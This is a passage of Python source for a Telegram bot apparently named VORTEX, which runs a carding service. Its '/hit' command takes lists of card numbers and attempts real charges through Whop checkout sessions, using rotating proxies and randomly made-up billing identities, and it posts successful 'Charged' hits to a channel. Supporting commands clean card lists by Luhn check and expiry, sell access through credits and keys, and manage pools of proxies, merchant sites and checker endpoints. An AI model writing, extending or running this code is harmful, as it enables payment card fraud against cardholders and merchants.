        if not chs_id or not client_secret:
            return {"success": False, "message": "No checkout session ID", "amount": amount, "currency": currency}
        session.cookies.set(f"whop_checkout_key_{chs_id}", client_secret, domain="whop.com")
        addr_obj = {"country": "US", "line1": cc["line1"], "city": cc["city"], "state": cc["state"], "postal_code": cc["postal"]}
        tok_payload = {"account_id": account_id, "type": "card", "payment_method": {"type": "card", "category": "card", "email": cc["email"], "card": {"token": stripe_token}, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr_obj}}, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr_obj}, "checkout_session_id": chs_id}
        headers_whop["x-trace-id"] = uuid.uuid4().hex
        r_tok = await asyncio.to_thread(_whop_req_retry, session, "POST", "https://whop.com/api/v1/confirmation_tokens", proxy_pool, json=tok_payload, headers=headers_whop, proxies=proxies, timeout=10)
        if not r_tok or r_tok.status_code >= 400:
            return {"success": False, "message": "Confirmation token failed", "amount": amount, "currency": "USD"}
        ctok = r_tok.json().get("id") or r_tok.json().get("confirmation_token")
        if not ctok:
            return {"success": False, "message": "Invalid confirmation token", "amount": amount, "currency": "USD"}
        headers_whop["x-trace-id"] = uuid.uuid4().hex
        confirm_payload = {"confirmation_token": ctok, "account_id": account_id, "billing_details": {"email": cc["email"], "name": cc["name"], "address": addr_obj}}
        r_pay = await asyncio.to_thread(_whop_req_retry, session, "POST", f"https://whop.com/api/v1/checkout_sessions/{chs_id}/confirm", proxy_pool, json=confirm_payload, headers=headers_whop, proxies=proxies, timeout=12)
        if not r_pay:
            return {"success": False, "message": "Payment request timed out", "amount": amount, "currency": "USD"}
        pay_res = r_pay.json()
        status = pay_res.get("status") or pay_res.get("payment_status", "")
        err_obj = pay_res.get("error") or {}
        err_msg = err_obj.get("message") or pay_res.get("message") or pay_res.get("decline_reason") or "Card Declined"
        if r_pay.status_code < 400 and status in ("succeeded", "paid", "complete"):
            return {"success": True, "message": "Payment successful", "amount": amount, "currency": currency}
        return {"success": False, "message": err_msg, "amount": amount, "currency": currency}
    except Exception as e:
        return {"success": False, "message": str(e)[:100], "amount": amount, "currency": currency}


@client.on(events.NewMessage(pattern=r"(?i)^[/.]hit\b"))
async def whop_hit_handler(event):
    user = await guard_user(event)
    if not user:
        return
    uid = event.sender_id
    parts = (event.raw_text or "").split()[1:]
    url, raw_text = "", ""
    if parts and parts[0].startswith("http"):
        url, raw_text = parts[0], " ".join(parts[1:])
    else:
        raw_text = " ".join(parts)
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.text:
            if not url:
                m_url = re.search(r"https?://[^\s]+", rm.text)
                if m_url:
                    url = m_url.group(0)
            raw_text += "\n" + rm.text
    if not url:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/hit https://whop.com/checkout/plan_xxx cc|mm|yy|cvv</code>", parse_mode="html")
    cards = extract_cards(raw_text)
    if not cards:
        return await event.reply(f"❌ <b><i>No valid cards found.</i></b>", parse_mode="html")
    limit = WHOP_ADMIN_LIMIT if is_admin(uid) else WHOP_USER_LIMIT
    cards = cards[:limit]
    proxies = load_proxies()
    if not proxies:
        return await event.reply(f"❌ <b><i>No proxies loaded.</i></b>", parse_mode="html")
    session_id = uuid.uuid4().hex[:8].upper()
    ACTIVE_WHOP[session_id] = {"stopped": False, "user_id": uid}
    sm = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        sm = await event.reply(
            f"🚀 <b><i>WHOP HITTER — RUNNING</i></b>\n{DIVIDER}\n📊 <b>Progress:</b> <code>0/{len(cards)}</code>\n{DIVIDER}\n{_footer_html()}",
            buttons=[[Button.inline("🛑 Stop", f"whop_stop:{session_id}".encode())]],
            parse_mode="html",
            link_preview=False
        )
    asyncio.create_task(_run_whop_worker(event, sm, url, cards, proxies, session_id, user))


@client.on(events.CallbackQuery(pattern=rb"^whop_stop:(.+)$"))
async def cb_whop_stop(event):
    sid = event.pattern_match.group(1).decode()
    proc = ACTIVE_WHOP.get(sid)
    if not proc:
        return await event.answer("Session ended.", alert=True)
    if event.sender_id != proc["user_id"] and not is_admin(event.sender_id):
        return await event.answer("Not your session!", alert=True)
    proc["stopped"] = True
    await event.answer("Stopped.")


async def _run_whop_worker(event, sm, url, cards, proxies, session_id, user):
    total, checked = len(cards), 0
    for card in cards:
        proc = ACTIVE_WHOP.get(session_id)
        if not proc or proc.get("stopped"):
            break
        px = pick_next_proxy(proxies)
        num, mm, yy, cvv = card.split("|")
        state = random.choice(list(STATE_ZIPS.keys()))
        cc_dict = {"number": num, "month": mm, "year": yy, "cvv": cvv, "email": f"{random.choice(FIRST_NAMES).lower()}.{random.choice(LAST_NAMES).lower()}{random.randint(10,9999)}@gmail.com", "name": f"{random.choice(FIRST_NAMES)} {random.choice(LAST_NAMES)}", "line1": f"{random.randint(100,9999)} {random.choice(STREETS)}", "city": STATE_CITY[state], "state": state, "postal": STATE_ZIPS[state]}
        bi = await get_bin_info(num)
        res = await process_whop_checkout(url, cc_dict, px["url"], proxies)
        checked += 1
        ok = res.get("success", False)
        amt_val = f"${res.get('amount', 0):.2f}"
        curr_val = res.get("currency", "USD")
        msg_txt = res.get("message", "Card Declined")
        if ok:
            paid_msg = format_card_result_ui("Charged", card, "Whop", msg_txt, amt_val, curr_val, bi, user)
            await event.reply(paid_msg, parse_mode="html", link_preview=False)
            if HITS_CHANNEL_ID:
                try:
                    group_hit = format_hits_channel_log("Charged", "Whop", msg_txt, amt_val, curr_val, user)
                    await client.send_message(HITS_CHANNEL_ID, group_hit, parse_mode="html", link_preview=False)
                except Exception:
                    pass
        status_line = "<b>Paid</b>" if ok else "<b>Not Paid</b>"
        if sm is not None:
            await safe_edit(
                sm,
                f"<b>Whop Checkout</b> · <code>{checked}/{total}</code>\n{DIVIDER}\n<b>Amount</b>   <code>{html.escape(amt_val)} {html.escape(curr_val)}</code>\n<b>Result</b>   {status_line}\n<b>Card</b>     <code>{card}</code>\n<b>Response</b> <code>{html.escape(msg_txt)}</code>\n{DIVIDER}\n{_footer_html()}",
                buttons=[[Button.inline("Stop Run", f"whop_stop:{session_id}".encode())]] if checked < total else None,
                parse_mode="html",
                link_preview=False
            )
    ACTIVE_WHOP.pop(session_id, None)


# ====================== TOOLS: /f & /split ======================
@client.on(events.NewMessage(pattern=r"(?i)^[/.]f\b"))
async def clean_cards_handler(event):
    user = await guard_user(event)
    if not user:
        return
    raw = re.sub(r"^[/.]f\s*", "", event.raw_text, flags=re.IGNORECASE).strip()
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm:
            if rm.document:
                fp = await rm.download_media()
                try:
                    if fp and os.path.exists(fp):
                        async with aiofiles.open(fp, "r", encoding="utf-8", errors="ignore") as f:
                            raw += "\n" + await f.read()
                finally:
                    if fp and os.path.exists(fp):
                        os.remove(fp)
            elif rm.text:
                raw += "\n" + rm.text
    cards = extract_cards(raw)
    if not cards:
        return await event.reply(f"⚠️ <b><i>Reply to a message or .txt file with</i></b> <code>/f</code>", parse_mode="html")
    valid_cards, removed_luhn, removed_exp = [], 0, 0
    for c in cards:
        num, mm, yy, cvv = c.split("|")
        if not luhn_valid(num):
            removed_luhn += 1
            continue
        if is_card_expired(mm, yy):
            removed_exp += 1
            continue
        valid_cards.append(c)
    summary = (
        f"🧹 <b><i>{html.escape(BOT_NAME)} // CC CLEANER</i></b>\n{DIVIDER}\n"
        f"📥 <b>Input:</b> <code>{len(cards)}</code>  |  ✅ <b>Clean:</b> <code>{len(valid_cards)}</code>\n"
        f"⏳ <b>Expired:</b> <code>{removed_exp}</code>  |  ❌ <b>Bad Luhn:</b> <code>{removed_luhn}</code>\n"
        f"{DIVIDER}\n{_footer_html()}"
    )
    if not valid_cards:
        return await event.reply(summary, parse_mode="html", link_preview=False)
    if len(valid_cards) <= 30:
        await event.reply(f"{summary}\n{SUB_DIV}\n<code>" + "\n".join(valid_cards) + "</code>", parse_mode="html", link_preview=False)
    else:
        out_fn = f"VORTEX_cleaned_{uuid.uuid4().hex[:6]}.txt"
        async with aiofiles.open(out_fn, "w", encoding="utf-8") as f:
            await f.write("\n".join(valid_cards))
        try:
            await event.reply(summary, file=out_fn, parse_mode="html", link_preview=False)
        finally:
            if os.path.exists(out_fn):
                os.remove(out_fn)


@client.on(events.NewMessage(pattern=r"(?i)^[/.]split$"))
async def split_start_handler(event):
    user = await guard_user(event)
    if not user:
        return
    PENDING_SPLIT[event.sender_id] = {"step": "await_file", "lines": []}
    await event.reply(f"✂️ <b><i>FILE SPLITTER</i></b>\n{DIVIDER}\n📤 <b><i>Upload a .txt file to split.</i></b>\n{DIVIDER}\n{_footer_html()}", parse_mode="html")


@client.on(events.NewMessage)
async def split_flow_listener(event):
    uid, state = event.sender_id, PENDING_SPLIT.get(event.sender_id)
    if not state:
        return
    if event.raw_text and event.raw_text.startswith(("/", ".")):
        return
    if state["step"] == "await_file":
        if not event.document:
            return
        fname = (getattr(event.file, "name", None) or "").lower()
        mime = (getattr(event.document, "mime_type", None) or "").lower()
        if fname and not fname.endswith(".txt") and "text" not in mime:
            return
        fp = await event.download_media()
        try:
            if not fp or not os.path.exists(fp):
                return
            async with aiofiles.open(fp, "r", encoding="utf-8", errors="ignore") as f:
                lines = [l.strip() for l in (await f.read()).splitlines() if l.strip()]
        finally:
            if fp and os.path.exists(fp):
                os.remove(fp)
        if not lines:
            PENDING_SPLIT.pop(uid, None)
            return await event.reply(f"❌ <b><i>Uploaded file is empty.</i></b>", parse_mode="html")
        PENDING_SPLIT[uid] = {"step": "await_count", "lines": lines}
        await event.reply(f"📄 <b><i>Loaded {len(lines)} lines. Enter lines per chunk (e.g.</i></b> <code>500</code><b><i>):</i></b>", parse_mode="html")
    elif state["step"] == "await_count":
        txt = (event.raw_text or "").strip()
        if not txt.isdigit() or int(txt) <= 0:
            return await event.reply(f"⚠️ <b><i>Enter a positive number:</i></b>", parse_mode="html")
        chunk_size, lines = int(txt), state["lines"]
        PENDING_SPLIT.pop(uid, None)
        chunks = [lines[i:i + chunk_size] for i in range(0, len(lines), chunk_size)]
        await event.reply(f"✂️ <b><i>Splitting {len(lines)} lines into {len(chunks)} chunks...</i></b>", parse_mode="html")
        for idx, chunk in enumerate(chunks, 1):
            part_fn = f"VORTEX_part_{idx}_of_{len(chunks)}.txt"
            async with aiofiles.open(part_fn, "w", encoding="utf-8") as f:
                await f.write("\n".join(chunk))
            try:
                await client.send_file(event.chat_id, part_fn, caption=f"📄 <b><i>Part {idx}/{len(chunks)}</i></b> (<code>{len(chunk)} lines</code>)", parse_mode="html")
            finally:
                if os.path.exists(part_fn):
                    os.remove(part_fn)


# ====================== USER REDEEM & CLAIM ======================
def _extract_code_arg(raw_text: str, cmd_prefix: str) -> str:
    body = re.sub(cmd_prefix, "", raw_text or "", flags=re.IGNORECASE).strip()
    if not body:
        return ""
    return body.split()[0].strip()


@client.on(events.NewMessage(pattern=r"(?i)^[/.]claim\b"))
async def claim_code_handler(event):
    user = await guard_user(event)
    if not user:
        return
    code_val = _extract_code_arg(event.raw_text, r"^[/.]claim\s*")
    if not code_val:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/claim [code]</code>", parse_mode="html")

    ok, res = await claim_credit_code(event.sender_id, code_val)
    if ok:
        updated = await get_user(event.sender_id) or {"credits": 0}
        return await event.reply(
            f"🎁 <b><i>CLAIMED</i></b>\n{DIVIDER}\n✅ <code>+{res} Credits</code> | Balance: <code>{updated.get('credits', 0)}</code>\n{DIVIDER}\n{_footer_html()}",
            parse_mode="html",
            link_preview=False
        )

    ok_k, msg_k = await redeem_stored_key(event.sender_id, code_val)
    if ok_k:
        return await event.reply(f"🎁 <b><i>REDEEMED</i></b>\n{DIVIDER}\n{msg_k}\n{DIVIDER}\n{_footer_html()}", parse_mode="html", link_preview=False)
    if msg_k != "NOT_FOUND":
        return await event.reply(f"❌ <b><i>{html.escape(msg_k)}</i></b>", parse_mode="html")

    return await event.reply(f"❌ <b><i>Invalid code.</i></b>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]redeem\b"))
async def redeem_key_handler(event):
    user = await guard_user(event)
    if not user:
        return
    key = _extract_code_arg(event.raw_text, r"^[/.]redeem\s*")
    if not key:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/redeem [key]</code>", parse_mode="html")

    ok_k, msg_k = await redeem_stored_key(event.sender_id, key)
    if ok_k:
        return await event.reply(f"🎁 <b><i>REDEEMED</i></b>\n{DIVIDER}\n{msg_k}\n{DIVIDER}\n{_footer_html()}", parse_mode="html", link_preview=False)
    if msg_k != "NOT_FOUND":
        return await event.reply(f"❌ <b><i>{html.escape(msg_k)}</i></b>", parse_mode="html")

    ok, res = await redeem_access_key(event.sender_id, key)
    if ok:
        days, exp = res
        return await event.reply(f"🎁 <b><i>REDEEMED</i></b>\n{DIVIDER}\n🎉 <code>{days}d</code> | <code>{exp} UTC</code>\n{DIVIDER}\n{_footer_html()}", parse_mode="html", link_preview=False)

    ok_c, res_c = await claim_credit_code(event.sender_id, key)
    if ok_c:
        updated = await get_user(event.sender_id) or {"credits": 0}
        return await event.reply(
            f"🎁 <b><i>CLAIMED</i></b>\n{DIVIDER}\n✅ <code>+{res_c} Credits</code> | Balance: <code>{updated.get('credits', 0)}</code>\n{DIVIDER}\n{_footer_html()}",
            parse_mode="html",
            link_preview=False
        )

    await event.reply(f"❌ <b><i>Invalid or already claimed key!</i></b>", parse_mode="html")


# ====================== ADMIN COMMANDS & PANEL ======================
@client.on(events.NewMessage(pattern=r"(?i)^[/.]broadcast\b"))
async def broadcast_handler(event):
    if not is_admin(event.sender_id):
        return
    msg_text = re.sub(r"^[/.]broadcast\s*", "", event.raw_text or "", flags=re.IGNORECASE).strip()
    reply_msg = await event.get_reply_message() if event.is_reply else None

    if not msg_text and not reply_msg:
        return await event.reply(
            f"⚠️ <b><i>Usage —</i></b> <code>/broadcast your message</code> <b><i>or reply to a message/media with</i></b> <code>/broadcast</code>",
            parse_mode="html"
        )

    users = await get_all_users()
    if not users:
        return await event.reply(f"❌ <b><i>No users found in database.</i></b>", parse_mode="html")

    formatted_bc = (
        f"📣 <b><i>{html.escape(BOT_NAME)} // ANNOUNCEMENT</i></b>\n"
        f"{DIVIDER}\n"
        f"<b><i>{html.escape(msg_text)}</i></b>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    ) if msg_text else None

    status_msg = await event.reply(
        f"📣 <b><i>BROADCAST STARTING</i></b>\n{DIVIDER}\n👥 <b>Total Users:</b> <code>{len(users)}</code>",
        parse_mode="html"
    )

    sent = failed = 0
    for u in users:
        uid = u.get("user_id")
        if not uid:
            continue
        try:
            if reply_msg:
                if reply_msg.media:
                    cap = formatted_bc or (f"📣 <b><i>{html.escape(BOT_NAME)} // ANNOUNCEMENT</i></b>\n{DIVIDER}\n<b><i>{html.escape(reply_msg.text or '')}</i></b>\n{DIVIDER}\n{_footer_html()}" if reply_msg.text else None)
                    await client.send_file(uid, reply_msg.media, caption=cap, parse_mode="html", link_preview=False)
                else:
                    body = formatted_bc or f"📣 <b><i>{html.escape(BOT_NAME)} // ANNOUNCEMENT</i></b>\n{DIVIDER}\n<b><i>{html.escape(reply_msg.text or '')}</i></b>\n{DIVIDER}\n{_footer_html()}"
                    await client.send_message(uid, body, parse_mode="html", link_preview=False)
            else:
                await client.send_message(uid, formatted_bc, parse_mode="html", link_preview=False)
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)

    await safe_edit(
        status_msg,
        f"📣 <b><i>BROADCAST COMPLETED</i></b>\n{DIVIDER}\n"
        f"✅ <b>Sent:</b> <code>{sent}</code>  |  ❌ <b>Failed:</b> <code>{failed}</code>\n"
        f"{DIVIDER}\n{_footer_html()}",
        parse_mode="html",
        link_preview=False,
        fallback_chat_id=event.chat_id,
        fallback_reply_to=event.id,
    )


@client.on(events.NewMessage(pattern=r"(?i)^[/.]addadmin\b"))
async def add_admin_handler(event):
    if event.sender_id not in ADMIN_IDS:
        return await event.reply(f"❌ <b><i>Owner only!</i></b>", parse_mode="html")
    parts = event.raw_text.split()
    target = None
    if len(parts) >= 2 and parts[1].isdigit():
        target = int(parts[1])
    elif event.is_reply:
        rm = await event.get_reply_message()
        if rm and rm.sender_id:
            target = int(rm.sender_id)
    if not target:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/addadmin [user_id]</code>", parse_mode="html")
    if not os.path.exists("admins.txt"):
        open("admins.txt", "w").close()
    with open("admins.txt", "r") as f:
        admins = f.read().splitlines()
    if str(target) not in admins:
        with open("admins.txt", "a") as f:
            f.write(f"{target}\n")
    await event.reply(f"✅ <b><i>Admin Added —</i></b> <code>{target}</code>", parse_mode="html")


async def _extract_text_or_file(event, cmd_regex: str) -> str:
    raw = re.sub(cmd_regex, "", event.raw_text or "", flags=re.IGNORECASE).strip()
    if event.is_reply:
        rm = await event.get_reply_message()
        if rm:
            if rm.document:
                fp = await rm.download_media()
                try:
                    if fp and os.path.exists(fp):
                        async with aiofiles.open(fp, "r", encoding="utf-8", errors="ignore") as f:
                            raw += "\n" + await f.read()
                finally:
                    if fp and os.path.exists(fp):
                        os.remove(fp)
            elif rm.text:
                raw += "\n" + rm.text
    return raw.strip()


@client.on(events.NewMessage(pattern=r"(?i)^[/.](addproxy|setproxy)\b"))
async def manage_proxy_handler(event):
    if not is_admin(event.sender_id):
        return
    cmd = event.pattern_match.group(1).lower()
    raw = await _extract_text_or_file(event, r"^[/.](addproxy|setproxy)\s*")
    if not raw:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/{cmd} ip:port:user:pass</code> <b><i>or reply to .txt</i></b>", parse_mode="html")
    valid_lines = [l.strip() for l in raw.splitlines() if parse_proxy_line(l)]
    if not valid_lines:
        return await event.reply(f"❌ <b><i>No valid proxies found!</i></b>", parse_mode="html")

    if cmd == "setproxy":
        async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
            await f.write("\n".join(valid_lines) + "\n")
        action_txt = "<b><i>Replaced proxy pool with</i></b>"
    else:
        existing = set()
        if os.path.exists(PROXY_FILE):
            async with aiofiles.open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
                existing = {l.strip() for l in (await f.read()).splitlines() if l.strip()}
        new_unique = [l for l in valid_lines if l not in existing]
        async with aiofiles.open(PROXY_FILE, "a", encoding="utf-8") as f:
            if new_unique:
                await f.write("\n".join(new_unique) + "\n")
        action_txt = f"<b><i>Appended</i></b> <code>{len(new_unique)}</code> <b><i>new proxies —</i></b>"

    await event.reply(f"✅ <b><i>Proxy Pool Updated</i></b>\n{action_txt} <b><i>Total:</i></b> <code>{len(load_proxies())}</code>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]delproxies$"))
async def del_proxies_handler(event):
    if not is_admin(event.sender_id):
        return
    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        await f.write("")
    await event.reply(f"🗑 <b><i>Cleared proxy pool.</i></b>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.](chkproxy|checkproxy)\b"))
async def chk_proxy_handler(event):
    if not is_admin(event.sender_id):
        return
    raw = await _extract_text_or_file(event, r"^[/.](chkproxy|checkproxy)\s*")
    if raw:
        targets = [p for l in raw.splitlines() if (p := parse_proxy_line(l))]
        if not targets:
            return await event.reply(f"❌ <b><i>No valid proxy found.</i></b>", parse_mode="html")
    else:
        targets = load_proxies()
        if not targets:
            return await event.reply(f"❌ <b><i>Proxy pool is empty!</i></b>", parse_mode="html")

    sample = targets[:15]
    status_msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        status_msg = await event.reply(f"🛡 <b><i>PROXY PROBE ({len(sample)}/{len(targets)})</i></b>\n{DIVIDER}\n⏳ <b><i>Testing...</i></b>", parse_mode="html")
    sem = asyncio.Semaphore(SHARED_WORKERS)
    async with _make_fast_session(10.0) as session:
        async def _run_p(px):
            async with sem:
                return await _probe_single_proxy(session, px)
        results = await asyncio.gather(*[_run_p(px) for px in sample])

    alive_cnt = sum(1 for r in results if r["alive"])
    lines = [
        f"🛡 <b><i>PROXY PROBE ({len(results)}/{len(targets)})</i></b>",
        f"🟢 <b><i>Alive:</i></b> <code>{alive_cnt}</code>  |  🔴 <b><i>Dead:</i></b> <code>{len(results) - alive_cnt}</code>",
        DIVIDER
    ]
    for r in results:
        icon = "🟢" if r["alive"] else "🔴"
        lines.append(f"{icon} <code>{html.escape(r['raw'])}</code>\n   ↳ <b><i>{html.escape(r['info'])}</i></b>")
    if status_msg is not None:
        await safe_edit(
            status_msg,
            "\n".join(lines)[:4096],
            parse_mode="html",
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply("\n".join(lines)[:4096], parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.](addsite|setsite)\b"))
async def manage_site_handler(event):
    if not is_admin(event.sender_id):
        return
    cmd = event.pattern_match.group(1).lower()
    raw = await _extract_text_or_file(event, r"^[/.](addsite|setsite)\s*")
    if not raw:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/{cmd} https://site.com</code> <b><i>or reply to .txt</i></b>", parse_mode="html")
    valid_sites = []
    for line in raw.splitlines():
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if "." in s:
            if not s.startswith(("http://", "https://")):
                s = f"https://{s}"
            valid_sites.append(s)
    if not valid_sites:
        return await event.reply(f"❌ <b><i>No valid sites found!</i></b>", parse_mode="html")

    _BAD_SITES.clear()
    if cmd == "setsite":
        async with aiofiles.open(SITES_FILE, "w", encoding="utf-8") as f:
            await f.write("\n".join(valid_sites) + "\n")
        action_txt = "<b><i>Replaced site pool with</i></b>"
    else:
        existing = set(load_sites())
        new_unique = [s for s in valid_sites if s not in existing]
        async with aiofiles.open(SITES_FILE, "a", encoding="utf-8") as f:
            if new_unique:
                await f.write("\n".join(new_unique) + "\n")
        action_txt = f"<b><i>Appended</i></b> <code>{len(new_unique)}</code> <b><i>new sites —</i></b>"

    await event.reply(f"✅ <b><i>Site Pool Updated</i></b>\n{action_txt} <b><i>Total:</i></b> <code>{len(load_sites())}</code>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]delsites$"))
async def del_sites_handler(event):
    if not is_admin(event.sender_id):
        return
    _BAD_SITES.clear()
    async with aiofiles.open(SITES_FILE, "w", encoding="utf-8") as f:
        await f.write("")
    await event.reply(f"🗑 <b><i>Cleared site pool.</i></b>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.](chksite|checksite)\b"))
async def chk_site_handler(event):
    if not is_admin(event.sender_id):
        return
    raw = await _extract_text_or_file(event, r"^[/.](chksite|checksite)\s*")
    if raw:
        targets = [l.strip() for l in raw.splitlines() if l.strip() and not l.strip().startswith("#") and "." in l.strip()]
        if not targets:
            return await event.reply(f"❌ <b><i>No valid site found.</i></b>", parse_mode="html")
    else:
        targets = load_sites()
        if not targets:
            return await event.reply(f"❌ <b><i>Site pool is empty!</i></b>", parse_mode="html")

    sample = targets[:15]
    status_msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        status_msg = await event.reply(f"🛒 <b><i>SITE PROBE ({len(sample)}/{len(targets)})</i></b>\n{DIVIDER}\n⏳ <b><i>Testing...</i></b>", parse_mode="html")
    sem = asyncio.Semaphore(SHARED_WORKERS)
    async with _make_fast_session(10.0) as session:
        async def _run_s(st):
            async with sem:
                return await _probe_single_site(session, st)
        results = await asyncio.gather(*[_run_s(st) for st in sample])

    alive_cnt = sum(1 for r in results if r["alive"])
    lines = [
        f"🛒 <b><i>SITE PROBE ({len(results)}/{len(targets)})</i></b>",
        f"🟢 <b><i>Online:</i></b> <code>{alive_cnt}</code>  |  🔴 <b><i>Dead:</i></b> <code>{len(results) - alive_cnt}</code>",
        DIVIDER
    ]
    for r in results:
        icon = "🟢" if r["alive"] else "🔴"
        lines.append(f"{icon} <code>{html.escape(r['site'])}</code>\n   ↳ <b><i>{html.escape(r['info'])}</i></b>")
    if status_msg is not None:
        await safe_edit(
            status_msg,
            "\n".join(lines)[:4096],
            parse_mode="html",
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply("\n".join(lines)[:4096], parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]setapi\b"))
async def set_api_handler(event):
    if not is_admin(event.sender_id):
        return
    raw_arg = re.sub(r"^[/.]setapi\s*", "", event.raw_text or "", flags=re.IGNORECASE).strip()
    new_list = _parse_api_list(raw_arg)
    if not new_list:
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/setapi url1, url2</code>", parse_mode="html")
    set_current_api_urls(new_list)
    await event.reply(f"✅ <b><i>Updated {len(new_list)} endpoint(s).</i></b>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.]addapi\b"))
async def add_api_handler(event):
    if not is_admin(event.sender_id):
        return
    raw_arg = re.sub(r"^[/.]addapi\s*", "", event.raw_text or "", flags=re.IGNORECASE).strip()
    if not _parse_api_list(raw_arg):
        return await event.reply(f"⚠️ <b><i>Usage —</i></b> <code>/addapi https://endpoint/chk</code>", parse_mode="html")
    all_apis = add_api_url(raw_arg)
    await event.reply(f"✅ <b><i>Endpoint Added ({len(all_apis)} Active).</i></b>", parse_mode="html")


@client.on(events.NewMessage(pattern=r"(?i)^[/.](clearapi|delapi)$"))
async def clear_api_handler(event):
    if not is_admin(event.sender_id):
        return
    set_current_api_urls([])
    await event.reply(f"🗑 <b><i>Cleared all API endpoints.</i></b>", parse_mode="html")


async def _ping_one_api(session: aiohttp.ClientSession, idx: int, ep: str) -> str:
    t0 = time.time()
    try:
        async with session.get(ep, timeout=aiohttp.ClientTimeout(total=6.0, connect=3.0), allow_redirects=True) as r:
            ms = int((time.time() - t0) * 1000)
            return f"• <b><i>{html.escape(f'Node #{idx}: HTTP {r.status} ({ms}ms) 🟢')}</i></b>\n  <code>{html.escape(ep)}</code>"
    except asyncio.TimeoutError:
        return f"• <b><i>{html.escape(f'Node #{idx}: Timeout 🔴')}</i></b>\n  <code>{html.escape(ep)}</code>"
    except Exception as e:
        return f"• <b><i>{html.escape(f'Node #{idx}: {type(e).__name__} 🔴')}</i></b>\n  <code>{html.escape(ep)}</code>"


@client.on(events.NewMessage(pattern=r"(?i)^[/.]api$"))
async def view_api_handler(event):
    if not is_admin(event.sender_id):
        return
    apis = get_api_urls()
    sites_count, proxies_count = len(load_sites()), len(load_proxies())
    if not apis:
        return await event.reply(
            f"🔌 <b><i>TELEMETRY (0)</i></b>\n{DIVIDER}\n<b><i>No API set. Use</i></b> <code>/setapi url</code>\n{DIVIDER}\n🛒 <b>Sites:</b> <code>{sites_count}</code>  |  🛡 <b>Proxies:</b> <code>{proxies_count}</code>",
            parse_mode="html"
        )
    msg = None
    if time.time() >= _EDIT_FLOOD_UNTIL:
        msg = await event.reply(f"🔌 <b><i>TELEMETRY ({len(apis)})</i></b>\n{DIVIDER}\n⏳ <b><i>Pinging...</i></b>", parse_mode="html")
    async with _make_fast_session(8.0) as session:
        status_lines = await asyncio.gather(*[_ping_one_api(session, idx, ep) for idx, ep in enumerate(apis, 1)])
    body_txt = "\n".join(status_lines)
    final_api_txt = (
        f"🔌 <b><i>TELEMETRY ({len(apis)})</i></b>\n{DIVIDER}\n{body_txt}\n{DIVIDER}\n"
        f"🛒 <b>Sites:</b> <code>{sites_count}</code>  |  🛡 <b>Proxies:</b> <code>{proxies_count}</code>"
    )
    if msg is not None:
        await safe_edit(
            msg,
            final_api_txt,
            parse_mode="html",
            link_preview=False,
            fallback_chat_id=event.chat_id,
            fallback_reply_to=event.id,
        )
    else:
        await event.reply(final_api_txt, parse_mode="html", link_preview=False)


def build_admin_panel():
    sites_count, proxies_count = len(load_sites()), len(load_proxies())
    apis_count = len(get_api_urls())
    text = (
        f"<b>Admin Console</b> · <code>{html.escape(BOT_NAME)}</code>\n"
        f"{DIVIDER}\n"
        f"<b>Endpoints</b> <code>{apis_count}</code>   <b>Workers</b> <code>{SHARED_WORKERS}x</code>\n"
        f"<b>Proxies</b>   <code>{proxies_count}</code>   <b>Sites</b>   <code>{sites_count}</code>\n"
        f"<b>Window</b>    <code>${LOW_AMOUNT_MIN:.0f}.00 – ${LOW_AMOUNT_MAX:.0f}.00</code>\n"
        f"{DIVIDER}\n"
        f"{_footer_html()}"
    )
    buttons = [
        [Button.inline("APIs, Proxies & Sites", b"adm_infra")],
        [Button.inline("Keys & Codes", b"adm_keys"), Button.inline("Users", b"adm_users")],
        [Button.inline("Plans & Credits", b"adm_plans"), Button.inline("Refresh", b"adm_home")]
    ]
    return text, buttons


@client.on(events.NewMessage(pattern=r"(?i)^[/.]admin$"))
async def admin_panel_handler(event):
    if not is_admin(event.sender_id):
        return
    text, buttons = build_admin_panel()
    await event.reply(text, buttons=buttons, parse_mode="html", link_preview=False)


@client.on(events.CallbackQuery(data=b"adm_home"))
async def cb_adm_home(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    text, buttons = build_admin_panel()
    edited = await safe_edit(event, text, buttons=buttons, parse_mode="html", link_preview=False, fallback_chat_id=event.chat_id)
    await event.answer("Refreshed!" if edited else "Up to date.")


@client.on(events.CallbackQuery(data=b"adm_infra"))
async def cb_adm_infra(event):
    if not is_admin(event.sender_id):
        return await event.answer("Admin only!", alert=True)
    text = (
        f"🌐 <b><i>INFRASTRUCTURE CONTROL</i></b>\n{DIVIDER}\n"
        f"🔌 <b><i>API —</i></b> <code>/api</code> | <code>/setapi u1, u2</code> | <code>/addapi u</code> | <code>/clearapi</code>\n"
